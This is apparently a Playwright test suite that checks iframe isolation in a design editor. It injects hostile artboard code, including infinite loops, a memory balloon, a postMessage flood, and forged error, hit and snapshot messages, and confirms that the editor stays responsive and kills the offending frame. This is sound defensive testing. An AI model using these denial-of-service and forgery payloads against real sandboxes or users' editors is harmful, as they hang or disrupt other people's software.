import { appendFileSync, writeFileSync } from "node:fs";
/**
 * Hostile artboards: what project code can do to the editor, the artboard
 * and the user, run against the real built app with real frames.
 *
 * Every attack goes through the app's own pipeline (`applyRemote`, the same
 * compile, the same `FrameHost`): the evil file replaces pages/pricing.tsx,
 * selecting pricing boots it in a live frame on its own hostname, and
 * landing next to it stays the normal control. A fresh page load between
 * attacks resets everything.
 *
 * The design under test: one hostname per artboard frame, so a spinning
 * frame gets its own process. For each attack the test records three
 * things: the editor (pan, select and edit another artboard within a
 * second?), the neighbour (keeps animating at 60fps, never reloaded?) and
 * the artboard (stopped with a message and a Reload button within five
 * seconds of hanging?). Fixes live in `editor/studio/frames.ts`,
 * `editor/studio/card.tsx` and `packages/areia/src/stage/protocol.ts`.
 *
 * Timing note: these are integration tests against the platform clock. Hang
 * detection windows, flood budgets and the evil frame's own timers are real
 * time by design; fake timers cannot drive a separate renderer process, so
 * the waits below name the condition they await, never a guess.
 */
import { get } from "node:http";
import { tmpdir } from "node:os";
import path from "node:path";

import { FRAME_POLICY, dropKindOf, parseFrameMessage } from "areia/stage";
import { chromium } from "playwright";
import type { Browser, CDPSession, Page } from "playwright";
import { afterAll, beforeAll, expect, test } from "vite-plus/test";

import { buildAndServe } from "./serve.ts";
import type { Served } from "./serve.ts";

declare global {
  interface Window {
    __clickArmed?: boolean;
    __evil?: {
      alertMs?: number;
      download?: string;
      editor?: string;
      fetchEditor?: string;
      fetchOther?: string;
      fullscreen?: string;
      held?: number;
      leak?: string;
      nested?: string;
      opened?: string;
      pointerLock?: string;
      popup?: string;
      saw?: string[];
      top?: string;
      violations?: string[];
    };
  }
}

/** Ports: hostile 5254, proof 5251, pictures 5253, canvas 5252, website 5255. */
const PORT = 5254;

const EVIL_ID = "pricing";
const EVIL_FILE = "pages/pricing.tsx";
const CONTROL_ID = "landing";

const MEASUREMENTS = `${tmpdir()}/hostile-measurements.jsonl`;

const root = path.join(import.meta.dirname, "..");
let browser: Browser | null = null;
let cdp: CDPSession | null = null;
let page: Page;
let app: Served;
const problems: string[] = [];

/** Chromium the way bench/canvas.ts launches it: full build, GPU on. */
const launch = (): Promise<Browser> =>
  chromium.launch({
    args: ["--enable-gpu", "--ignore-gpu-blocklist", "--use-angle=vulkan"],
    channel: "chromium",
  });

const ready = async (target: Page): Promise<void> => {
  // One retry: the previous test may have just swapped the browser while a
  // navigation was in flight, aborting it with a detached frame. `load` (not
  // `networkidle`) is enough: the selector and host waits below pin
  // readiness, and the preview serves static files with nothing in flight.
  /* oxlint-disable eslint/no-await-in-loop -- readiness retries run serially: each navigation must settle before the next one starts. */
  for (let attempt = 0; attempt < 3; attempt += 1) {
    try {
      await target.goto(app.url, { waitUntil: "load" });
      await target.waitForSelector("[data-studio]");
      await target.waitForFunction(
        () => window.__studio && [...window.__studio.hosts.keys()].length > 0,
        null,
        { timeout: 30_000 },
      );

      return;
    } catch {
      await target.waitForTimeout(500);
    }
  }
  /* oxlint-enable eslint/no-await-in-loop */

  throw new Error("the studio never became ready");
};

beforeAll(async () => {
  writeFileSync(MEASUREMENTS, "");
  app = await buildAndServe(root, PORT);
  browser = await launch();
  cdp = await browser.newBrowserCDPSession();
  page = await browser.newPage({ viewport: { height: 1080, width: 1920 } });
  page.on("pageerror", (error) => problems.push(error.message));
  await ready(page);
}, 240_000);

afterAll(async () => {
  await browser?.close();
  browser = null;
  cdp = null;

  app?.stop();
});

/** A clean page: fixtures back, frames rebooted, flood stopped, memory freed. */
const fresh = async (): Promise<void> => {
  await ready(page);
};

/** Touch the landing file: an editor-side edit while a neighbour spins. */
const touchLanding = (): Promise<boolean> =>
  page.evaluate(() => {
    const studio = window.__studio;
    const file = "pages/landing.tsx";
    const before = String(studio.state().files.get(file));

    // A comment line: a valid edit that recompiles. Appending the file to
    // itself (the old shape here) duplicates every declaration and the
    // commit rightly refuses it.
    return studio.applyRemote({
      author: "hostile-test",
      base: studio.revision(),
      edits: [
        {
          end: before.length,
          file,
          insert: "\n// hostile-touch\n",
          start: before.length,
        },
      ],
      id: `hostile-touch-${String(Date.now())}`,
    });
  });

/** Replace the evil artboard's file with `attack` plus its own source. */
const poison = (attack: string): Promise<boolean> =>
  page.evaluate(
    (args: { attack: string; file: string }) => {
      const studio = window.__studio;
      const before = String(studio.state().files.get(args.file));

      return studio.applyRemote({
        author: "hostile-test",
        base: studio.revision(),
        edits: [
          {
            end: before.length,
            file: args.file,
            insert: `${args.attack}\n${before}`,
            start: 0,
          },
        ],
        id: `hostile-${String(Date.now())}`,
      });
    },
    { attack, file: EVIL_FILE },
  );

/** Select an artboard through the app, without waiting for its frame. */
const selectId = (id: string): Promise<void> =>
  page.evaluate((target: string) => window.__studio.select(target), id);

/** Pick a point of an artboard through the app. */
const pickAt = (id: string, point: { x: number; y: number }): Promise<void> =>
  page.evaluate(
    (args: { id: string; point: { x: number; y: number } }) =>
      window.__studio.pick(args.id, args.point.x, args.point.y),
    { id, point },
  );

/** Select an artboard and wait until its frame boots. */
const selectLive = async (id: string): Promise<void> => {
  await selectId(id);
  await page.waitForFunction((target: string) => window.__studio.hosts.has(target), id, {
    polling: 200,
    timeout: 60_000,
  });
};

/** The drop counters of one live frame. */
const droppedOf = (id: string): Promise<Record<string, number>> =>
  page.evaluate((target: string) => window.__studio.hosts.get(target)?.dropped ?? {}, id);

/** Wait for one frame's boot to finish. Hanging loads never resolve. */
const awaitLoad = (id: string): Promise<null> =>
  page.evaluate(
    (target: string) => window.__studio.hosts.get(target)?.lastLoad.then(() => null) ?? null,
    id,
  );

/** One frame's current token. A hang reload rotates it; a hung load does not. */
const frameToken = (id: string): Promise<string> =>
  page.evaluate((target: string) => window.__studio.hosts.get(target)?.token ?? "missing", id);

/** One frame's hostname id, from its iframe's own URL. */
const frameIdOf = (id: string): Promise<string> =>
  page.evaluate((target: string) => {
    const src =
      document.querySelector(`[data-artboard="${target}"] iframe[title]`)?.getAttribute("src") ??
      "";

    return src.split("//")[1]?.split("--")[0] ?? "";
  }, id);

/**
 * Pick until the selection lands. One hit-test has a five-second fuse and a
 * busy machine can burn it; picking again rides out the jank.
 */
const pickRetry = async (
  id: string,
  point: { x: number; y: number },
  timeout = 20_000,
): Promise<void> => {
  await expect
    .poll(
      async () => {
        await pickAt(id, point);

        return page.evaluate(() => window.__studio.selected().element !== null);
      },
      { interval: 2000, timeout },
    )
    .toBe(true);
};

const SMOOTH_P95_MS = 100;

const quantile = (values: readonly number[], at: number): number => {
  const sorted = values.toSorted((a, b) => a - b);

  return sorted[Math.min(sorted.length - 1, Math.floor(at * sorted.length))] ?? 0;
};

const recordGaps = (name: string, gaps: readonly number[]): void => {
  appendFileSync(
    MEASUREMENTS,
    `${JSON.stringify({ frames: gaps.length, name, p95: quantile(gaps, 0.95) })}\n`,
  );
};

/**
 * Editor frame gaps over `ms` wall clock, resolving on time even when the
 * editor's own rAF starves (a shared-thread hang would do that). Few frames
 * back means the page was frozen; many small gaps means it stayed smooth.
 */
const sampleGaps = (target: Page, ms: number): Promise<number[]> =>
  target.evaluate((windowMs: number) => {
    const done = Promise.withResolvers<number[]>();
    const gaps: number[] = [];
    const framesNeeded = Math.ceil((windowMs / 1000) * 60);
    let frames = 0;
    let last = 0;

    const tick = (now: number): void => {
      if (last > 0) {
        gaps.push(now - last);
      }

      last = now;
      frames += 1;

      if (frames < framesNeeded) {
        requestAnimationFrame(tick);
      } else {
        done.resolve(gaps);
      }
    };

    requestAnimationFrame(tick);
    window.setTimeout(() => done.resolve(gaps), windowMs + 1000);

    return done.promise;
  }, ms);

/**
 * Neighbour frames painted over `ms`: the count a healthy 60fps compositor
 * draws. A frame wedged in a shared process draws nothing; its own process
 * keeps painting. Resolves on a node-side timeout even if the frame dies.
 */
const frameRaf = (id: string, ms: number): Promise<number> =>
  page
    .frameLocator(`[data-artboard="${id}"] iframe[title]`)
    .locator("body")
    .evaluate((body: Element, windowMs: number) => {
      void body;
      const { promise, resolve } = Promise.withResolvers<number>();
      let frames = 0;
      const start = performance.now();

      const tick = (): void => {
        frames += 1;

        if (performance.now() - start < windowMs) {
          requestAnimationFrame(tick);
        } else {
          resolve(frames);
        }
      };

      requestAnimationFrame(tick);
      window.setTimeout(() => resolve(frames), windowMs + 1000);

      return promise;
    }, ms);

/** Artboard frame targets by their hostname ids, through the browser. */
const artTargets = async (): Promise<string[]> => {
  if (!cdp) {
    return [];
  }

  // SAFETY: CDP Target.getTargets returns this shape; the filter below reads only these fields.
  const { targetInfos } = (await cdp.send("Target.getTargets")) as {
    targetInfos: { targetId: string; type: string; url: string }[];
  };

  return targetInfos
    .filter((info) => info.url.includes("--artboard."))
    .map((info) => info.url.split("//")[1]?.split("--")[0] ?? "");
};

/** Live renderer processes, through the browser. */
const rendererCount = async (): Promise<number> => {
  if (!cdp) {
    return -1;
  }

  // SAFETY: CDP SystemInfo.getProcessInfo returns this shape; unknown entries would fail the filter below, not the cast.
  const { processInfo } = (await cdp.send("SystemInfo.getProcessInfo")) as {
    processInfo: { type: string }[];
  };

  return processInfo.filter((entry) => /render/iu.test(entry.type)).length;
};

const deadOverlay = (id: string) =>
  page.locator(`[data-artboard="${id}"]`, { hasText: "Reload artboard" });

const deadText = (id: string): Promise<string> =>
  deadOverlay(id)
    .textContent()
    .then((text) => text ?? "");

const frameBody = (id: string) =>
  page.frameLocator(`[data-artboard="${id}"] iframe[title]`).locator("body");

const CONTROL_POINT = { x: 720, y: 270 };

/** Snapshot the live host directly, bypassing the retire queue. */
const liveShot = (id: string): Promise<{ height: number; width: number } | null> =>
  page.evaluate((target: string) => {
    const host = window.__studio.hosts.get(target);

    if (!host) {
      return null;
    }

    const board = window.__studio.state().manifest.artboards.find((entry) => entry.id === target);

    if (!board) {
      return null;
    }

    return host
      .snapshot(1, board.width, board.height)
      .then((shot) => {
        const out = { height: shot.height, width: shot.width };
        shot.bitmap.close();

        return out;
      })
      .catch(() => null);
  }, id);

// oxlint-disable-next-line anti-slop/no-unknown-parameters -- the parser is the schema under test; these helpers feed it untrusted shapes on purpose.
const hit = (box: unknown) =>
  parseFrameMessage({
    box,
    copy: 0,
    kind: "hit",
    mark: "pages/pricing.tsx:0",
    requestId: 1,
    token: "t",
  });

// oxlint-disable-next-line anti-slop/no-unknown-parameters -- the same boundary test: oversized and mistyped pictures go straight to the parser.
const shot = (bitmap: unknown, width: unknown, height: unknown) =>
  parseFrameMessage({
    bitmap,
    height,
    kind: "shot",
    requestId: 1,
    token: "t",
    width,
  });

const flood = (payloads: readonly string[]): string =>
  `addEventListener("message", (event) => {
    const data = event.data;
    if (data && typeof data.token === "string") { window.__tok = data.token; }
  });
  let __shape = 0;
  const __shapes = [${payloads.join(",")}];
  setInterval(() => {
    const token = window.__tok;
    if (typeof token !== "string") { return; }
    for (let i = 0; i < 200; i += 1) {
      __shape = (__shape + 1) % __shapes.length;
      const shape = __shapes[__shape];
      window.parent.postMessage(
        shape === "__pong__" ? { kind: "pong", requestId: 1, token } : shape,
        "*"
      );
    }
  }, 20);`;

// A fresh 1x1 red bitmap per snapshot request: the forgery is captured in
// about a millisecond, so it always arrives before the runtime's real
// picture and the inbox must skip it. A new bitmap each time because a
// transferred bitmap cannot be sent twice.
const forger = (width: string, height: string): string =>
  `addEventListener("message", (event) => {
    const data = event.data;
    if (data && data.kind === "snapshot") {
      const paint = document.createElement("canvas");
      paint.width = 1;
      paint.height = 1;
      const context = paint.getContext("2d");
      if (context) {
        context.fillStyle = "red";
        context.fillRect(0, 0, 1, 1);
      }
      const requestId = data.requestId;
      const token = data.token;
      createImageBitmap(paint).then((bitmap) => {
        window.parent.postMessage(
          { bitmap, height: ${height}, kind: "shot", requestId, token, width: ${width} },
          "*",
          [bitmap]
        );
      });
    }
  });`;

test("the inbox rejects garbage and absurd boxes, and files forged kinds", () => {
  expect(parseFrameMessage(null)).toBeNull();
  expect(parseFrameMessage("garbage")).toBeNull();
  expect(parseFrameMessage(42)).toBeNull();
  expect(parseFrameMessage([])).toBeNull();
  expect(parseFrameMessage({ kind: "no-such-kind", token: "x" })).toBeNull();
  expect(parseFrameMessage({ kind: "hit" })).toBeNull();
  expect(parseFrameMessage({ kind: "hit", requestId: 1, token: "t" })).toBeNull();

  // The parser checks shape, not ownership: any string token parses. The
  // token is not a secret from same-realm project code; it only stops other
  // windows, and the host compares it, not the parser.
  expect(
    parseFrameMessage({
      copy: 0,
      kind: "hit",
      mark: null,
      requestId: 1,
      token: "forged",
    }),
  ).toBeNull();
  expect(
    parseFrameMessage({
      box: null,
      copy: 0,
      kind: "hit",
      mark: "pages/pricing.tsx:0",
      requestId: 1,
      token: "forged",
    }),
  ).not.toBeNull();

  expect(hit({ height: 10, width: 10, x: 1, y: 2 })).not.toBeNull();
  expect(hit({ height: 10, width: 10, x: Number.NaN, y: 2 })).toBeNull();
  expect(hit({ height: 10, width: 10, x: Number.POSITIVE_INFINITY, y: 2 })).toBeNull();
  expect(hit({ height: 10, width: 10, x: 1, y: -3 })).not.toBeNull();
  expect(hit({ height: -10, width: 10, x: 1, y: 2 })).toBeNull();
  expect(hit({ height: 10, width: 1e9, x: 0, y: 0 })).toBeNull();
  expect(hit({ height: 10, width: 10, x: 0, y: 0, z: 1 })).not.toBeNull();

  // Node has no ImageBitmap, so every picture is rejected here; the browser
  // suites prove real pictures pass. What the parser can still check
  // without one: anything that is not a bitmap, and wrong sizes.
  expect(shot(new ArrayBuffer(4), 1, 1)).toBeNull();
  expect(shot("png", 1, 1)).toBeNull();
  expect(shot(null, 1, 1)).toBeNull();
  expect(shot({}, 1, 1)).toBeNull();
  expect(shot({ height: 1, width: 1 }, 1, 1)).toBeNull();

  expect(dropKindOf({ kind: "hit" })).toBe("hit");
  expect(dropKindOf({ kind: "flood" })).toBe("flood");
  expect(dropKindOf({ kind: "constructor" })).toBe("other");
  expect(dropKindOf({ kind: "__proto__" })).toBe("other");
  expect(dropKindOf({ kind: "x".repeat(10_000) })).toBe("other");
  expect(dropKindOf({ kind: 42 })).toBe("other");
  expect(dropKindOf(null)).toBe("other");
  expect(dropKindOf("garbage")).toBe("other");
});

test("the frame page answers only on artboard hosts, and the editor only on its own", async () => {
  const editor = new URL(app.url);
  const frameHost = `s01--artboard.${editor.hostname}:${editor.port}`;

  // The editor serves the app and 404s the frame page: the frame never
  // shares the editor's origin, so per-hostname processes cannot collapse.
  // Its policy names only its own frames (the fixed pool) and frames no
  // one: a self-navigating frame is refused anywhere else.
  const editorRoot = await fetch(app.url);

  expect(editorRoot.status).toBe(200);

  const editorPolicy = editorRoot.headers.get("content-security-policy") ?? "";

  expect(editorPolicy).toContain("frame-src");
  expect(editorPolicy).toContain(`s01--artboard.${editor.hostname}`);
  expect(editorPolicy).toContain(`s32--artboard.${editor.hostname}`);
  expect(editorPolicy).toContain("frame-ancestors 'none'");
  expect(editorRoot.headers.get("x-content-type-options")).toBe("nosniff");
  expect(editorRoot.headers.get("referrer-policy")).toBe("no-referrer");

  const editorFrame = await fetch(`${app.url}/frame.html`);

  expect(editorFrame.status).toBe(404);

  // A pool hostname serves the frame page with the frame policy as real
  // headers, plus its static script — and nothing else. The script must
  // load from the same host: the frame has no other source for it. No
  // remote source is allowed anywhere: assets arrive as data: URLs.
  const frameUrl = `${editor.protocol}//${frameHost}/frame.html`;
  const frame = await fetch(frameUrl);

  expect(frame.status).toBe(200);
  expect(frame.headers.get("content-type")).toContain("text/html");
  expect(frame.headers.get("origin-agent-cluster")).toBe("?1");
  expect(frame.headers.get("x-content-type-options")).toBe("nosniff");
  expect(frame.headers.get("referrer-policy")).toBe("no-referrer");

  const policy = frame.headers.get("content-security-policy") ?? "";

  expect(policy).toContain("default-src 'none'");
  expect(policy).toContain("connect-src 'none'");
  expect(policy).toContain("worker-src 'none'");
  expect(policy).toContain("frame-src 'none'");
  expect(policy).toContain("object-src 'none'");
  expect(policy).toContain("'unsafe-eval'");
  expect(policy).toContain("img-src data: blob:");
  expect(policy).not.toContain("https:");
  expect(policy).toContain(`frame-ancestors ${editor.origin}`);

  const frameRoot = await fetch(`${editor.protocol}//${frameHost}/`);

  expect(frameRoot.status).toBe(404);

  const script = await fetch(`${editor.protocol}//${frameHost}/areia-frame.min.js`);

  expect(script.status).toBe(200);

  // Outside the pool, names are refused everywhere: a squatted artboard
  // name gets no frame page, no script and no editor; trailing dots and
  // nested labels never pass either.
  const refused = [
    `forged--artboard.${editor.hostname}:${editor.port}`,
    `s01--artboard.${editor.hostname}.:${editor.port}`,
    `x.s01--artboard.${editor.hostname}:${editor.port}`,
    `s33--artboard.${editor.hostname}:${editor.port}`,
  ];

  // Not every one of these names resolves, so the Host header carries it.
  const statusOf = async (host: string, route: string): Promise<number> => {
    const { promise, reject, resolve } = Promise.withResolvers<number>();
    get(
      {
        headers: { host },
        hostname: "localhost",
        path: route,
        port: editor.port,
      },
      (response) => {
        response.resume();
        resolve(response.statusCode ?? 0);
      },
    ).on("error", reject);

    return await promise;
  };

  /* oxlint-disable eslint/no-await-in-loop -- serial header probes: each refused hostname is its own verdict. */
  for (const host of refused) {
    // 403 when the preview server's own host check says no first.
    expect([403, 404], host).toContain(await statusOf(host, "/frame.html"));
    expect([403, 404], host).toContain(await statusOf(host, "/"));
  }
  /* oxlint-enable eslint/no-await-in-loop */
});

test("an endless loop at load: neighbours animate, editor smooth, artboard dead within 5s", async () => {
  await fresh();

  const landingToken = await frameToken(CONTROL_ID);

  expect(await poison("while (true) {}")).toBe(true);
  await selectLive(EVIL_ID);
  const hungAt = Date.now();
  const evilId = await frameIdOf(EVIL_ID);
  const renderersBefore = await rendererCount();

  expect(evilId).not.toBe("");

  // The loop is already spinning (the load never answers). While it spins,
  // the neighbour paints its own frames and the editor paints its own: two
  // seconds at 60fps on both, measured at once.
  const [neighbourFrames, gaps] = await Promise.all([
    frameRaf(CONTROL_ID, 2000),
    sampleGaps(page, 2000),
  ]);

  recordGaps("load-loop-isolated", gaps);

  expect(neighbourFrames).toBeGreaterThan(100);
  expect(gaps.length).toBeGreaterThan(100);
  expect(quantile(gaps, 0.95)).toBeLessThan(SMOOTH_P95_MS);

  // Select, pan and edit the control artboard while the evil one spins. All
  // three are editor-side, so all three answer within a second — except the
  // edit's own promise, which also waits for the evil frame's reload job to
  // settle on its retire. The files land at once; the promise lands after.
  const selectedAt = Date.now();
  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );

  expect(Date.now() - selectedAt).toBeLessThan(1000);

  await page.evaluate((target: string) => window.__studio.center(target), CONTROL_ID);

  const editedAt = Date.now();
  const applied = touchLanding();

  await expect
    .poll(
      () =>
        page.evaluate(() =>
          String(window.__studio.state().files.get("pages/landing.tsx")).includes("hostile-touch"),
        ),
      { timeout: 3000 },
    )
    .toBe(true);

  expect(Date.now() - editedAt).toBeLessThan(3000);

  // The hung load trips its deadline twice and retires the card with a
  // message and a Reload button, within five seconds of hanging.
  await deadOverlay(EVIL_ID).waitFor({ timeout: 15_000 });
  const retiredMs = Date.now() - hungAt;

  appendFileSync(
    MEASUREMENTS,
    `${JSON.stringify({ frames: 0, name: "load-loop-retire-ms", p95: retiredMs })}\n`,
  );

  expect(retiredMs).toBeLessThan(6000);
  await expect
    .poll(() => deadText(EVIL_ID), { timeout: 15_000 })
    .toMatch(/kept hanging|did not answer/u);

  expect(await applied).toBe(true);

  // The neighbours were never reloaded for the evil loop: the control kept
  // its frame and its token, and shows no dead overlay.
  expect(await frameToken(CONTROL_ID)).toBe(landingToken);
  expect(await deadOverlay(CONTROL_ID).count()).toBe(0);

  // The hung frame's process really went away: its iframe is unmounted and
  // no artboard target carries its hostname anymore.
  expect(await page.locator(`[data-artboard="${EVIL_ID}"] iframe[title]`).count()).toBe(0);
  expect(await artTargets()).not.toContain(evilId);

  // Retiring one frame never grows the renderer set.
  expect(await rendererCount()).toBeLessThanOrEqual(renderersBefore);

  // The editor is still smooth afterwards: the loop never touched it.
  const after = await sampleGaps(page, 1500);

  expect(quantile(after, 0.95)).toBeLessThan(SMOOTH_P95_MS);
}, 60_000);

test("a loop that starts after 3s: retired within 5s of hanging, neighbours untouched", async () => {
  await fresh();

  const landingToken = await frameToken(CONTROL_ID);
  const renderersBefore = await rendererCount();

  expect(await poison("setTimeout(() => { while (true) {} }, 3000);")).toBe(true);
  await selectLive(EVIL_ID);
  await awaitLoad(EVIL_ID);

  const evilToken = await frameToken(EVIL_ID);

  // The editor stays smooth across the moment the loop starts: the whole
  // first hang and its silent reload happen inside this window.
  const gaps = await sampleGaps(page, 3500);
  recordGaps("delayed-loop-isolated", gaps);

  expect(gaps.length).toBeGreaterThan(100);
  expect(quantile(gaps, 0.95)).toBeLessThan(SMOOTH_P95_MS);

  // The first hang reloads silently (the token rotates); the re-armed bomb
  // spins again and the second close hang retires the frame with a message.
  await expect.poll(() => frameToken(EVIL_ID), { timeout: 10_000 }).not.toBe(evilToken);

  const secondHangAt = Date.now();

  await deadOverlay(EVIL_ID).waitFor({ timeout: 15_000 });
  const retiredMs = Date.now() - secondHangAt;

  appendFileSync(
    MEASUREMENTS,
    `${JSON.stringify({ frames: 0, name: "delayed-loop-retire-ms", p95: retiredMs })}\n`,
  );

  expect(retiredMs).toBeLessThan(5000);
  await expect.poll(() => deadText(EVIL_ID), { timeout: 15_000 }).toMatch(/kept hanging/u);

  // The neighbour never reloaded and never died: its token is unchanged and
  // the editor still selects it within a second.
  expect(await frameToken(CONTROL_ID)).toBe(landingToken);
  expect(await deadOverlay(CONTROL_ID).count()).toBe(0);

  const selectedAt = Date.now();
  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );

  expect(Date.now() - selectedAt).toBeLessThan(1000);

  expect(await rendererCount()).toBeLessThanOrEqual(renderersBefore);

  // A fresh page recovers everything: the poison is gone with the reload.
  await fresh();
  await selectId(CONTROL_ID);
  await pickRetry(CONTROL_ID, CONTROL_POINT);
}, 60_000);

test("a click-triggered loop takes only its own frame down with it", async () => {
  await fresh();

  const landingToken = await frameToken(CONTROL_ID);

  expect(
    await poison(
      `window.__clickArmed = true;
      document.addEventListener("click", () => { while (true) {} });`,
    ),
  ).toBe(true);
  await selectLive(EVIL_ID);
  await awaitLoad(EVIL_ID);

  const armedToken = await frameToken(EVIL_ID);

  // The card overlay eats real clicks (they become picks), so the click is
  // dispatched inside the frame: only then does project code hear it. The
  // dispatch gate below waits for the armed document to be current, so no
  // click lands in a stale document that never spins.
  await expect
    .poll(
      () =>
        frameBody(EVIL_ID)
          .evaluate(() => window.__clickArmed ?? false)
          .catch(() => false),
      { timeout: 15_000 },
    )
    .toBe(true);

  // The loop starts inside the click dispatch, so only a click that missed
  // ever returns. One that landed stays pending, or rejects because the
  // hang detector already took the spinning document away.
  const clickOnce = (): Promise<boolean> =>
    Promise.race([
      frameBody(EVIL_ID)
        .evaluate((body: HTMLElement) => body.click(), undefined, {
          timeout: 500,
        })
        .then(() => false)
        .catch(() => true),
      page.waitForTimeout(800).then(() => true),
    ]);

  // The first hang reloads the frame silently, and the fresh document is
  // armed again; the second one retires the artboard. Click whenever the
  // frame is up, until the artboard is dead.
  let lastSpinAt = 0;
  let retiredAt = 0;

  /* oxlint-disable eslint/no-await-in-loop -- each round reads the frame's current state before it clicks. */
  for (let round = 0; round < 50 && retiredAt === 0; round += 1) {
    const clickedAt = Date.now();

    if ((await deadOverlay(EVIL_ID).count()) > 0) {
      retiredAt = clickedAt;
    } else if (await clickOnce()) {
      lastSpinAt = clickedAt;
    } else {
      await page.waitForTimeout(100);
    }
  }
  /* oxlint-enable eslint/no-await-in-loop */

  expect(await frameToken(EVIL_ID)).not.toBe(armedToken);
  expect(lastSpinAt).toBeGreaterThan(0);
  expect(retiredAt).toBeGreaterThan(0);

  const retiredMs = retiredAt - lastSpinAt;

  appendFileSync(
    MEASUREMENTS,
    `${JSON.stringify({ frames: 0, name: "click-loop-retire-ms", p95: retiredMs })}\n`,
  );

  expect(retiredMs).toBeLessThan(5000);
  await expect.poll(() => deadText(EVIL_ID), { timeout: 15_000 }).toMatch(/kept hanging/u);

  // Only its own frame went down: the neighbour kept its token and no
  // overlay, and editor-side selection still answers within a second.
  expect(await frameToken(CONTROL_ID)).toBe(landingToken);
  expect(await deadOverlay(CONTROL_ID).count()).toBe(0);

  const selectedAt = Date.now();
  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );

  expect(Date.now() - selectedAt).toBeLessThan(1000);
}, 90_000);

test("memory growth: the editor stays smooth while the frame balloons", async () => {
  await fresh();
  expect(
    await poison(
      "window.__evil = { held: 0 }; const __bins = []; setInterval(() => { if (__bins.length < 20) { __bins.push(new Uint8Array(25 << 20)); window.__evil.held += 25; } }, 250);",
    ),
  ).toBe(true);
  await selectLive(EVIL_ID);

  // Capped at 500MB: the old 4GB probe endangered the machine for no extra
  // isolation signal; half a gigabyte already proves the editor is unaffected.
  await expect
    .poll(() => frameBody(EVIL_ID).evaluate(() => window.__evil?.held ?? 0), {
      timeout: 20_000,
    })
    .toBeGreaterThan(400);

  const gaps = await sampleGaps(page, 2000);
  recordGaps("memory-growth", gaps);

  expect(gaps.length).toBeGreaterThan(30);
  expect(quantile(gaps, 0.95)).toBeLessThan(SMOOTH_P95_MS);

  // Selecting the control artboard stays fast: selection is editor-side,
  // while into-frame answers may ride out the allocation storm.
  const selectedAt = Date.now();
  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );

  expect(Date.now() - selectedAt).toBeLessThan(1000);
}, 60_000);

test("10k postMessages a second: dropped, then the flooder is stopped", async () => {
  await fresh();

  // All three shapes at once, rotating: a valid-token pong flood (the
  // counted kind), garbage (the shared other bucket) and a wrong-token
  // pong (same token check the inbox unit test pins). One pass covers every
  // drop bucket and the kill.
  expect(
    await poison(
      flood(['"__pong__"', '"garbage"', '{ kind: "pong", requestId: 1, token: "nope" }']),
    ),
  ).toBe(true);
  await selectLive(EVIL_ID);

  // The editor stays usable under the flood: selecting the control
  // artboard is editor-side and answers within a second.
  const selectedAt = Date.now();
  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );

  expect(Date.now() - selectedAt).toBeLessThan(1000);

  // The drops accumulate from the first abusive second, while the frame is
  // still alive to count them: read them before the kill unmounts the host.
  await expect
    .poll(
      async () => Object.values(await droppedOf(EVIL_ID)).reduce((sum, count) => sum + count, 0),
      { timeout: 10_000 },
    )
    .toBeGreaterThan(100);

  // Three abusive seconds in a row stop the flooder with a message.
  await deadOverlay(EVIL_ID).waitFor({ timeout: 20_000 });
  await expect.poll(() => deadText(EVIL_ID), { timeout: 20_000 }).toMatch(/flooding/u);
}, 60_000);

test("a forged runtime error marks only its own card, and Reload recovers", async () => {
  await fresh();
  expect(
    await poison(
      `addEventListener("message", (event) => {
        const data = event.data;
        if (data && typeof data.token === "string") { window.__tok = data.token; }
      });
      setTimeout(() => {
        window.parent.postMessage({ kind: "frame-error", message: "HACKED: free artboards", token: window.__tok }, "*");
      }, 1000);`,
    ),
  ).toBe(true);
  await selectLive(EVIL_ID);

  // The live card subscribes to its own host's frame-error, so the forgery
  // breaks its own card only: the inbox drops cross-window noise by source
  // and token, and the card routes by artboard id, never broadcast.
  await deadOverlay(EVIL_ID).waitFor({ timeout: 20_000 });
  await expect.poll(() => deadText(EVIL_ID), { timeout: 20_000 }).toMatch(/HACKED/u);
  expect(await deadOverlay(CONTROL_ID).count()).toBe(0);

  // A forged error is an error, not a retirement: the frame stays mounted
  // (only a killed frame unmounts) and Reload reboots it in place.
  expect(await page.locator(`[data-artboard="${EVIL_ID}"] iframe[title]`).count()).toBe(1);

  await page
    .locator(`[data-artboard="${EVIL_ID}"]`, { hasText: "Reload artboard" })
    .getByRole("button", { name: "Reload artboard" })
    .click();
  await expect.poll(() => deadOverlay(EVIL_ID).count(), { timeout: 5000 }).toBe(0);
  await expect
    .poll(() => page.evaluate((target: string) => window.__studio.hosts.has(target), EVIL_ID), {
      timeout: 30_000,
    })
    .toBe(true);

  // The editor answers beside the forgery: selecting is editor-side, and
  // the control frame is healthy, so the pick lands (retrying past jank).
  const selectedAt = Date.now();
  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );

  expect(Date.now() - selectedAt).toBeLessThan(1000);

  await pickRetry(CONTROL_ID, CONTROL_POINT);
}, 60_000);

test("a forged hit with an absurd box is rejected and the real one wins", async () => {
  await fresh();
  expect(
    await poison(
      `addEventListener("message", (event) => {
        const data = event.data;
        if (data && data.kind === "hit-test") {
          window.parent.postMessage(
            { box: { height: 10, width: 1000000000, x: 0, y: 0 }, copy: 0, kind: "hit", mark: "pages/pricing.tsx:0", requestId: data.requestId, token: data.token },
            "*"
          );
        }
      });`,
    ),
  ).toBe(true);
  await selectLive(EVIL_ID);

  // The forged answer arrives first (a synchronous post beats the runtime's
  // async measure) but the parser rejects the 1e9 box, so the real answer
  // still resolves the request with a sane box. The host request is used
  // directly: selection would also need the outline, which is another
  // agent's area.
  await expect
    .poll(
      () =>
        page.evaluate(
          (args: { id: string; point: { x: number; y: number } }) =>
            window.__studio.hosts
              .get(args.id)
              ?.hitTest(args.point.x, args.point.y)
              .then((answer) => answer.box !== null && answer.box.width < 1_000_000)
              .catch(() => false) ?? false,
          { id: EVIL_ID, point: { x: 720, y: 450 } },
        ),
      { timeout: 15_000 },
    )
    .toBe(true);

  const dropped = await droppedOf(EVIL_ID);

  expect(dropped.hit ?? 0).toBeGreaterThan(0);
}, 60_000);

